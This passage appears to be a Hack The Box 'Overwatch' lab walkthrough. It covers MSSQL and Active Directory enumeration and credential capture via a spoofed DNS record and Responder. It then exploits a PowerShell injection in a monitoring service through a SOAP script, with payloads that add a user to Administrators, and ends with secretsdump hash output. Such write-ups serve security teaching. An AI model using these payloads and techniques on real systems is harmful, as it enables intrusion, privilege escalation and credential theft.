sys                  public     NULL               NULL        NULL            b'4         '                                                          NULL
```

```
SQL (OVERWATCH\sqlsvc  dbo@overwatch)> enum_logins
name               type_desc       is_disabled   sysadmin   securityadmin   serveradmin   setupadmin   processadmin   diskadmin   dbcreator   bulkadmin
----------------   -------------   -----------   --------   -------------   -----------   ----------   ------------   ---------   ---------   ---------
sa                 SQL_LOGIN                 1          1               0             0            0              0           0           0           0
BUILTIN\Users      WINDOWS_GROUP             0          0               0             0            0              0           0           0           0
OVERWATCH\sqlsvc   WINDOWS_LOGIN             0          0               0             0            0              0           0           0           0
SQL (OVERWATCH\sqlsvc  dbo@overwatch
```

```
SQL (OVERWATCH\sqlsvc  dbo@overwatch)> SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES WHERE TABLE_CATALOG = 'overwatch';
TABLE_NAME
----------
Eventlog
SQL (OVERWATCH\sqlsvc  dbo@overwatch)> SELECT column_name, data_type FROM information_schema.columns WHERE table_name = 'Eventlog';
column_name   data_type
-----------   ---------
Id            int
Timestamp     datetime
EventType     varchar
Details       varchar
SQL (OVERWATCH\sqlsvc  dbo@overwatch)> SELECT *  FROM information_schema.columns WHERE table_name = 'Eventlog';
TABLE_CATALOG   TABLE_SCHEMA   TABLE_NAME   COLUMN_NAME   ORDINAL_POSITION   COLUMN_DEFAULT   IS_NULLABLE   DATA_TYPE   CHARACTER_MAXIMUM_LENGTH   CHARACTER_OCTET_LENGTH   NUMERIC_PRECISION   NUMERIC_PRECISION_RADIX   NUMERIC_SCALE   DATETIME_PRECISION   CHARACTER_SET_CATALOG   CHARACTER_SET_SCHEMA   CHARACTER_SET_NAME   COLLATION_CATALOG   COLLATION_SCHEMA   COLLATION_NAME                 DOMAIN_CATALOG   DOMAIN_SCHEMA   DOMAIN_NAME
-------------   ------------   ----------   -----------   ----------------   --------------   -----------   ---------   ------------------------   ----------------------   -----------------   -----------------------   -------------   ------------------   ---------------------   --------------------   ------------------   -----------------   ----------------   ----------------------------   --------------   -------------   -----------
overwatch       dbo            Eventlog     Id                           1   NULL             b'NO'         int                             NULL                     NULL                  10                        10               0                 NULL   NULL                    NULL                   NULL                 NULL                NULL               NULL                           NULL             NULL            NULL
overwatch       dbo            Eventlog     Timestamp                    2   NULL             b'YES'        datetime                        NULL                     NULL                NULL                      NULL            NULL                    3   NULL                    NULL                   NULL                 NULL                NULL               NULL                           NULL             NULL            NULL
overwatch       dbo            Eventlog     EventType                    3   NULL             b'YES'        varchar                           -1                       -1                NULL                      NULL            NULL                 NULL   NULL                    NULL                   iso_1                NULL                NULL               SQL_Latin1_General_CP1_CI_AS   NULL             NULL            NULL
overwatch       dbo            Eventlog     Details                      4   NULL             b'YES'        varchar                           -1                       -1                NULL                      NULL            NULL                 NULL   NULL                    NULL                   iso_1                NULL                NULL               SQL_Latin1_General_CP1_CI_AS   NULL             NULL            NULL
SQL (OVERWATCH\sqlsvc  dbo@overwatch)>
```

## Rusthound

```
rusthound-ce -d overwatch.htb -u sqlsvc -p TI0LKcfHzZw1Vv -c -z
```

```
 rusthound-ce -d overwatch.htb -u sqlsvc -p TI0LKcfHzZw1Vv -c -z
---------------------------------------------------
Initializing RustHound-CE at 17:23:02 on 01/25/26
Powered by @g0h4n_0
---------------------------------------------------

[2026-01-25T11:53:02Z INFO  rusthound_ce] Verbosity level: Info
[2026-01-25T11:53:02Z INFO  rusthound_ce] Collection method: All
[2026-01-25T11:53:02Z INFO  rusthound_ce::ldap] Connected to OVERWATCH.HTB Active Directory!
[2026-01-25T11:53:02Z INFO  rusthound_ce::ldap] Starting data collection...
[2026-01-25T11:53:03Z INFO  rusthound_ce::ldap] Ldap filter : (objectClass=*)
[2026-01-25T11:53:05Z INFO  rusthound_ce::ldap] All data collected for NamingContext DC=overwatch,DC=htb
[2026-01-25T11:53:05Z INFO  rusthound_ce::ldap] Ldap filter : (objectClass=*)
[2026-01-25T11:53:25Z INFO  rusthound_ce::ldap] All data collected for NamingContext CN=Configuration,DC=overwatch,DC=htb
[2026-01-25T11:53:25Z INFO  rusthound_ce::ldap] Ldap filter : (objectClass=*)
[2026-01-25T11:53:35Z INFO  rusthound_ce::ldap] All data collected for NamingContext CN=Schema,CN=Configuration,DC=overwatch,DC=htb
[2026-01-25T11:53:35Z INFO  rusthound_ce::ldap] Ldap filter : (objectClass=*)
[2026-01-25T11:53:36Z INFO  rusthound_ce::ldap] All data collected for NamingContext DC=DomainDnsZones,DC=overwatch,DC=htb
[2026-01-25T11:53:36Z INFO  rusthound_ce::ldap] Ldap filter : (objectClass=*)
[2026-01-25T11:53:36Z INFO  rusthound_ce::ldap] All data collected for NamingContext DC=ForestDnsZones,DC=overwatch,DC=htb
[2026-01-25T11:53:36Z INFO  rusthound_ce::api] Starting the LDAP objects parsing...
[2026-01-25T11:53:36Z INFO  rusthound_ce::objects::domain] MachineAccountQuota: 10
[2026-01-25T11:53:36Z INFO  rusthound_ce::api] Parsing LDAP objects finished!
[2026-01-25T11:53:36Z INFO  rusthound_ce::json::checker] Starting checker to replace some values...
[2026-01-25T11:53:36Z INFO  rusthound_ce::json::checker] Checking and replacing some values finished!
[2026-01-25T11:53:36Z INFO  rusthound_ce::json::maker::common] 106 users parsed!
[2026-01-25T11:53:36Z INFO  rusthound_ce::json::maker::common] 62 groups parsed!
[2026-01-25T11:53:36Z INFO  rusthound_ce::json::maker::common] 6 computers parsed!
[2026-01-25T11:53:36Z INFO  rusthound_ce::json::maker::common] 2 ous parsed!
[2026-01-25T11:53:36Z INFO  rusthound_ce::json::maker::common] 1 domains parsed!
[2026-01-25T11:53:36Z INFO  rusthound_ce::json::maker::common] 2 gpos parsed!
[2026-01-25T11:53:36Z INFO  rusthound_ce::json::maker::common] 73 containers parsed!
[2026-01-25T11:53:36Z INFO  rusthound_ce::json::maker::common] .//20260125172336_overwatch-htb_rusthound-ce.zip created!

RustHound-CE Enumeration Completed at 17:23:36 on 01/25/26! Happy Graphing!
```

![Overwatch(/assets/img/posts/overwatch/image_1.png)

```
SQL (OVERWATCH\sqlsvc  dbo@overwatch)> EXEC sp_linkedservers;

SRV_NAME             SRV_PROVIDERNAME   SRV_PRODUCT   SRV_DATASOURCE       SRV_PROVIDERSTRING   SRV_LOCATION   SRV_CAT
------------------   ----------------   -----------   ------------------   ------------------   ------------   -------
S200401\SQLEXPRESS   SQLNCLI            SQL Server    S200401\SQLEXPRESS   NULL                 NULL           NULL
SQL07                SQLNCLI            SQL Server    SQL07                NULL                 NULL           NULL
SQL (OVERWATCH\sqlsvc  dbo@overwatch)>
SQL (OVERWATCH\sqlsvc  dbo@overwatch)> EXEC sp_helplinkedsrvlogin 'SQL07';
Linked Server   Local Login   Is Self Mapping   Remote Login
-------------   -----------   ---------------   ------------
SQL (OVERWATCH\sqlsvc  dbo@overwatch)> EXEC ('SELECT SYSTEM_USER') AT SQL07;

INFO(S200401\SQLEXPRESS): Line 1: OLE DB provider "MSOLEDBSQL" for linked server "SQL07" returned message "Login timeout expired".
INFO(S200401\SQLEXPRESS): Line 1: OLE DB provider "MSOLEDBSQL" for linked server "SQL07" returned message "A network-related or instance-specific error has occurred while establishing a connection to SQL Server. Server is not found or not accessible. Check if instance name is correct and if SQL Server is configured to allow remote connections. For more information see SQL Server Books Online.".
ERROR(MSOLEDBSQL): Line 0: Named Pipes Provider: Could not open a connection to SQL Server [64].
```

```
──(kali㉿kali)-[~/htb/overwatch]
└─$ bloodyAD --host 10.129.15.35 -d overwatch.htb -u sqlsvc -p TI0LKcfHzZw1Vv add dnsRecord SQL07 10.10.15.18
[+] SQL07 has been successfully added
```

```
sudo responder -I tun0
```

```
SQL (OVERWATCH\sqlsvc  guest@master)> EXEC sp_helplinkedsrvlogin 'SQL07';
Linked Server   Local Login   Is Self Mapping   Remote Login
-------------   -----------   ---------------   ------------
SQL (OVERWATCH\sqlsvc  guest@master)> EXEC ('SELECT SYSTEM_USER') AT SQL07;
INFO(S200401\SQLEXPRESS): Line 1: OLE DB provider "MSOLEDBSQL" for linked server "SQL07" returned message "Communication link failure".
ERROR(MSOLEDBSQL): Line 0: TCP Provider: An existing connection was forcibly closed by the remote host.
```

```
[+] Listening for events...

[MSSQL] Cleartext Client   : 10.129.15.35
[MSSQL] Cleartext Hostname : SQL07 ()
[MSSQL] Cleartext Username : sqlmgmt
[MSSQL] Cleartext Password : bIhBbzMMnB82yx
```

- Username : sqlmgmt

- Password : bIhBbzMMnB82yx

```
┌──(kali㉿kali)-[~/htb/overwatch]
└─$ nxc winrm overwatch.htb -u sqlmgmt -p 'bIhBbzMMnB82yx'
WINRM       10.129.15.35    5985   S200401          [*] Windows Server 2022 Build 20348 (name:S200401) (domain:overwatch.htb)
WINRM       10.129.15.35    5985   S200401          [+] overwatch.htb\sqlmgmt:bIhBbzMMnB82yx (Pwn3d!)
┌──(kali㉿kali)-[~/htb/overwatch]
└─$ evil-winrm -i overwatch.htb -u sqlmgmt -p 'bIhBbzMMnB82yx'

Evil-WinRM shell v3.9

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\sqlmgmt\Documents>
```

```
*Evil-WinRM* PS C:\Users> dir

    Directory: C:\Users

Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
d-----         5/16/2025   4:06 PM                Administrator
d-r---         5/16/2025   4:06 PM                Public
d-----         5/16/2025   8:08 PM                sqlmgmt
```

```
*Evil-WinRM* PS C:\Users> Get-WindowsFeature AD-Domain-Services

Display Name                                            Name                       Install State
------------                                            ----                       -------------
[X] Active Directory Domain Services                    AD-Domain-Services             Installed

*Evil-WinRM* PS C:\Users> whoami /all

USER INFORMATION
----------------

User Name         SID
================= =============================================
overwatch\sqlmgmt S-1-5-21-2797066498-1365161904-233915892-1105

GROUP INFORMATION
-----------------

Group Name                                  Type             SID          Attributes
=========================================== ================ ============ ==================================================
Everyone                                    Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users             Alias            S-1-5-32-580 Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                               Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access  Alias            S-1-5-32-554 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                        Well-known group S-1-5-2      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users            Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization              Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication            Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Plus Mandatory Level Label            S-1-16-8448

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled

USER CLAIMS INFORMATION
-----------------------

User claims unknown.

Kerberos support for Dynamic Access Control on this device has been disabled.
*Evil-WinRM* PS C:\Users> Get-ADDomain | Select ms-DS-MachineAccountQuota

ms-DS-MachineAccountQuota
-------------------------

*Evil-WinRM* PS C:\Users>
```

```
┌──(kali㉿kali)-[~/htb/overwatch/dnSpy]
└─$ addcomputer.py \
  -computer-name EVILPC$ \
  -computer-pass 'Passw0rd!' \
  -domain overwatch.htb \
  -dc-ip 10.129.15.35 \
  overwatch/sqlmgmt

Impacket v0.14.0.dev0+20251107.4500.2f1d6eb2 - Copyright Fortra, LLC and its affiliated companies

Password:
[!] No DC host set and 'overwatch' doesn't look like a FQDN. DNS resolution of short names will probably fail.
[*] Successfully added machine account EVILPC$ with password Passw0rd!.
```

```
┌──(kali㉿kali)-[~/htb/overwatch/dnSpy]
└─$ lookupsid.py overwatch.htb/sqlmgmt:bIhBbzMMnB82yx@10.129.15.35
Impacket v0.14.0.dev0+20251107.4500.2f1d6eb2 - Copyright Fortra, LLC and its affiliated companies

[*] Brute forcing SIDs at 10.129.15.35
[*] StringBinding ncacn_np:10.129.15.35[\pipe\lsarpc]
[*] Domain SID is: S-1-5-21-2797066498-1365161904-233915892
498: OVERWATCH\Enterprise Read-only Domain Controllers (SidTypeGroup)
```

## Powershell injection

From source code of overview.exe we found the powershell injection

The PowerShell injection vulnerability is in MonitoringService.KillProcess(string processName), where untrusted input (processName) is concatenated into a PowerShell script string and then executed as script.

Specifically, these lines create the issue:

```
string scriptContents = "Stop-Process -Name " + processName + " -Force";
...
pipeline.Commands.AddScript(scriptContents);
```

Because AddScript() parses and runs whatever string you give it as PowerShell script, any attacker-controlled content spliced into that string can become additional PowerShell statements (classic script injection).

In PowerShell, ; is a statement separator, so if processName contains ; [new command], the injected command is treated as a second statement and executed.

```
param (
    [string]$Url = "http://localhost:8000/MonitorService",
    [string]$Payload = "dummy; whoami; #"
)

Write-Host "[*] Target URL: $Url"
Write-Host "[*] Payload: $Payload"
Write-Host ""

# Build the SOAP Request
$Xml = @"
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/">
  <s:Body>
    <KillProcess xmlns="http://tempuri.org/">
      <processName>$Payload</processName>
    </KillProcess>
  </s:Body>
</s:Envelope>
"@

try {
    $Response = Invoke-WebRequest `
        -Uri $Url `
        -Method Post `
        -ContentType "text/xml" `
        -Body $Xml `
        -Headers @{
            "SOAPAction" = "http://tempuri.org/IMonitoringService/KillProcess"
        } `
        -UseBasicParsing

    # Extract and clean the result
    if ($Response.Content -match "<KillProcessResult>(.*?)</KillProcessResult>") {
        $Result = $matches[1]

        # Decode HTML entities
        $Result = $Result `
            -replace "&#xD;", "`r" `
            -replace "&#xA;", "`n" `
            -replace "&lt;", "<" `
            -replace "&gt;", ">"

        Write-Host "[+] Command Output:"
        Write-Host "-------------------"
        Write-Host $Result
    }
    else {
        Write-Host "[!] No KillProcessResult found"
        Write-Host "Raw Response:"
        Write-Host $Response.Content
    }
}
catch {
    Write-Host "[!] Error occurred"
    Write-Host $_
}
```

![Overwatch(/assets/img/posts/overwatch/image_2.png)

```
*Evil-WinRM* PS C:\Users\sqlmgmt\Documents> .\Invoke-MonitorService.ps1 `
  -Payload "test; whoami /all; #"
[*] Target URL: http://localhost:8000/MonitorService
[*] Payload: test; whoami /all; #

[!] No KillProcessResult found
Raw Response:
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body><KillProcessResponse xmlns="http://tempuri.org/"><KillProcessResult>&#xD;
USER INFORMATION&#xD;
----------------&#xD;
&#xD;
User Name           SID     &#xD;
=================== ========&#xD;
nt authority\system S-1-5-18&#xD;
&#xD;
&#xD;
GROUP INFORMATION&#xD;
-----------------&#xD;
&#xD;
Group Name                             Type             SID          Attributes                                        &#xD;
====================================== ================ ============ ==================================================&#xD;
BUILTIN\Administrators                 Alias            S-1-5-32-544 Enabled by default, Enabled group, Group owner    &#xD;
Everyone                               Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group&#xD;
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group&#xD;
Mandatory Label\System Mandatory Level Label            S-1-16-16384                                                   &#xD;
&#xD;
&#xD;
PRIVILEGES INFORMATION&#xD;
----------------------&#xD;
&#xD;
Privilege Name                            Description                                                        State   &#xD;
========================================= ================================================================== ========&#xD;
SeAssignPrimaryTokenPrivilege             Replace a process level token                                      Disabled&#xD;
SeLockMemoryPrivilege                     Lock pages in memory                                               Enabled &#xD;
SeIncreaseQuotaPrivilege                  Adjust memory quotas for a process                                 Disabled&#xD;
SeTcbPrivilege                            Act as part of the operating system                                Enabled &#xD;
SeSecurityPrivilege                       Manage auditing and security log                                   Disabled&#xD;
SeTakeOwnershipPrivilege                  Take ownership of files or other objects                           Disabled&#xD;
SeLoadDriverPrivilege                     Load and unload device drivers                                     Disabled&#xD;
SeSystemProfilePrivilege                  Profile system performance                                         Enabled &#xD;
SeSystemtimePrivilege                     Change the system time                                             Disabled&#xD;
SeProfileSingleProcessPrivilege           Profile single process                                             Enabled &#xD;
SeIncreaseBasePriorityPrivilege           Increase scheduling priority                                       Enabled &#xD;
SeCreatePagefilePrivilege                 Create a pagefile                                                  Enabled &#xD;
SeCreatePermanentPrivilege                Create permanent shared objects                                    Enabled &#xD;
SeBackupPrivilege                         Back up files and directories                                      Disabled&#xD;
SeRestorePrivilege                        Restore files and directories                                      Disabled&#xD;
SeShutdownPrivilege                       Shut down the system                                               Disabled&#xD;
SeDebugPrivilege                          Debug programs                                                     Enabled &#xD;
SeAuditPrivilege                          Generate security audits                                           Enabled &#xD;
SeSystemEnvironmentPrivilege              Modify firmware environment values                                 Disabled&#xD;
SeChangeNotifyPrivilege                   Bypass traverse checking                                           Enabled &#xD;
SeUndockPrivilege                         Remove computer from docking station                               Disabled&#xD;
SeManageVolumePrivilege                   Perform volume maintenance tasks                                   Disabled&#xD;
SeImpersonatePrivilege                    Impersonate a client after authentication                          Enabled &#xD;
SeCreateGlobalPrivilege                   Create global objects                                              Enabled &#xD;
SeIncreaseWorkingSetPrivilege             Increase a process working set                                     Enabled &#xD;
SeTimeZonePrivilege                       Change the time zone                                               Enabled &#xD;
SeCreateSymbolicLinkPrivilege             Create symbolic links                                              Enabled &#xD;
SeDelegateSessionUserImpersonatePrivilege Obtain an impersonation token for another user in the same session Enabled &#xD;
&#xD;
&#xD;
USER CLAIMS INFORMATION&#xD;
-----------------------&#xD;
&#xD;
User claims unknown.&#xD;
&#xD;
Kerberos support for Dynamic Access Control on this device has been disabled.&#xD;
&#xD;
</KillProcessResult></KillProcessResponse></s:Body></s:Envelope>
*Evil-WinRM* PS C:\Users\sqlmgmt\Documents>
```

```
*Evil-WinRM* PS C:\Users\sqlmgmt\Documents> .\Invoke-MonitorService.ps1 `
  -Payload "test; net localgroup Administrators sqlmgmt /add
; #"
[*] Target URL: http://localhost:8000/MonitorService
[*] Payload: test; net localgroup Administrators sqlmgmt /add
; #

[!] No KillProcessResult found
Raw Response:
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body><KillProcessResponse xmlns="http://tempuri.org/"><KillProcessResult>The command completed successfully.&#xD;
&#xD;
&#xD;
</KillProcessResult></KillProcessResponse></s:Body></s:Envelope>
```

```
*Evil-WinRM* PS C:\Users\sqlmgmt\Documents> .\Invoke-MonitorService.ps1 `
  -Payload "test; net localgroup Administrators; #"
[*] Target URL: http://localhost:8000/MonitorService
[*] Payload: test; net localgroup Administrators; #

[!] No KillProcessResult found
Raw Response:
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/"><s:Body><KillProcessResponse xmlns="http://tempuri.org/"><KillProcessResult>Alias name     Administrators&#xD;
Comment        Administrators have complete and unrestricted access to the computer/domain&#xD;
&#xD;
Members&#xD;
&#xD;
-------------------------------------------------------------------------------&#xD;
Administrator&#xD;
Domain Admins&#xD;
Enterprise Admins&#xD;
sqlmgmt&#xD;
The command completed successfully.&#xD;
&#xD;
&#xD;
</KillProcessResult></KillProcessResponse></s:Body></s:Envelope>
*Evil-WinRM* PS C:\Users\sqlmgmt\Documents>
```

![Overwatch(/assets/img/posts/overwatch/image_3.png)

- Exit the shell relogin take it affect

```
┌──(kali㉿kali)-[~/htb/overwatch]
└─$ secretsdump.py overwatch.htb/sqlmgmt:bIhBbzMMnB82yx@overwatch.htb
Impacket v0.14.0.dev0+20251107.4500.2f1d6eb2 - Copyright Fortra, LLC and its affiliated companies

[*] Service RemoteRegistry is in stopped state
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0x2aabc1e8bc70fdfc93ffebecf0f15993
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:269fa056205bbf5d47fc2c3682dbbce6:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
```

Summary:

-

Starting credentials and AD enumeration, PowerShell monitor service abuse, relogon and secretsdump.
